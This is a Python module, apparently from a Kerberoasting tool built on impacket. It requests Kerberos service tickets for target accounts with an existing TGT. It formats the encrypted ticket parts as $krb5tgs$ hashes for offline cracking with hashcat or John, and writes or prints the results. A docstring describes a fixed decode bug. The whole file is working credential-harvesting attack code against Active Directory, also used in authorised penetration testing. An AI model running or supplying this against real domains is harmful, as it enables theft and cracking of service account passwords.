"""Kerberos TGS requesting and $krb5tgs$ hash formatting.

FIX vs the original: the AES128/AES256 branches called ``.decode)``
(missing parentheses) instead of ``.decode()`` — that would have put a
bound method object into the hash string. Both lines are fixed here.

Supported encryption types (hashcat $krb5tgs$ format):
RC4-HMAC (23), AES128-CTS-HMAC-SHA1-96 (17), AES256-CTS-HMAC-SHA1-96 (18),
DES-CBC-MD5 (3). Anything else is skipped with an error log.
"""

import os
import traceback

from binascii import hexlify
from pyasn1.codec.der import decoder

from impacket.krb5 import constants
from impacket.krb5.asn1 import TGS_REP
from impacket.krb5.types import Principal
from impacket.krb5.kerberosv5 import getKerberosTGS

from .logger import logger


def obtain_krb_hash(tgt, sam_account_name, target_domain, kdc_host, verbosity=0):
    """Request a TGS for ``target_domain\\sam_account_name`` and format it.

    ``tgt`` is the dict built in cli.main() (``KDC_REP`` / ``cipher`` /
    ``sessionKey``). Returns the ``$krb5tgs$...`` string, or ``None`` on
    error (the error is logged; a traceback is printed only at ``-v``).
    """
    down_level_logon_name = target_domain + "\\" + sam_account_name
    try:
        principal_name = Principal()
        principal_name.type = constants.PrincipalNameType.NT_MS_PRINCIPAL.value
        principal_name.components = [down_level_logon_name]

        tgs, cipher, old_session_key, session_key = getKerberosTGS(
            principal_name, target_domain, kdc_host,
            tgt['KDC_REP'], tgt['cipher'], tgt['sessionKey'])

        spn = '%s/%s' % (target_domain, sam_account_name)
        decoded_tgs = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
        etype = decoded_tgs['ticket']['enc-part']['etype']
        cipher_bytes = decoded_tgs['ticket']['enc-part']['cipher'].asOctets()

        if etype == constants.EncryptionTypes.rc4_hmac.value:
            entry = '$krb5tgs$%d$*%s$%s$%s*$%s$%s' % (
                constants.EncryptionTypes.rc4_hmac.value, sam_account_name,
                decoded_tgs['ticket']['realm'], spn.replace(':', '~'),
                hexlify(cipher_bytes[:16]).decode(),
                hexlify(cipher_bytes[16:]).decode())
        elif etype == constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value:
            entry = '$krb5tgs$%d$%s$%s$*%s*$%s$%s' % (
                constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value,
                sam_account_name, decoded_tgs['ticket']['realm'],
                spn.replace(':', '~'),
                hexlify(cipher_bytes[-12:]).decode(),
                hexlify(cipher_bytes[:-12]).decode())  # FIXED: was .decode)
        elif etype == constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value:
            entry = '$krb5tgs$%d$%s$%s$*%s*$%s$%s' % (
                constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value,
                sam_account_name, decoded_tgs['ticket']['realm'],
                spn.replace(':', '~'),
                hexlify(cipher_bytes[-12:]).decode(),
                hexlify(cipher_bytes[:-12]).decode())  # FIXED: was .decode)
        elif etype == constants.EncryptionTypes.des_cbc_md5.value:
            entry = '$krb5tgs$%d$*%s$%s$%s*$%s$%s' % (
                constants.EncryptionTypes.des_cbc_md5.value, sam_account_name,
                decoded_tgs['ticket']['realm'], spn.replace(':', '~'),
                hexlify(cipher_bytes[:16]).decode(),
                hexlify(cipher_bytes[16:]).decode())
        else:
            logger.error('Skipping %s/%s due to incompatible e-type %d' % (
                decoded_tgs['ticket']['sname']['name-string'][0],
                decoded_tgs['ticket']['sname']['name-string'][1], etype))
            return None

        return entry
    except Exception as e:
        if verbosity >= 1:
            traceback.print_exc()
        logger.debug("Exception: %s" % e)
        logger.error('Principal: %s - %s' % (down_level_logon_name, str(e)))
        return None


def handle_result(filename, result, user, output_format='hashcat'):
    """Write a hash to ``filename`` or print it (``john`` prepends ``user:``)."""
    if result is None:
        return

    # Prepend the username for better output with John.
    if output_format == 'john':
        result = user + ':' + result

    if filename is not None and filename != '':
        if len(os.path.dirname(filename)) != 0:
            if not os.path.exists(os.path.dirname(filename)):
                os.makedirs(os.path.dirname(filename), exist_ok=True)
        if not os.path.exists(filename):
            open(filename, "w").close()
        with open(filename, 'a') as f:
            logger.success("Writing hash to file for (%s)" % user)
            f.write(result.strip() + "\n")
    else:
        logger.success("Printing hash for (%s)" % user)
        print(result)
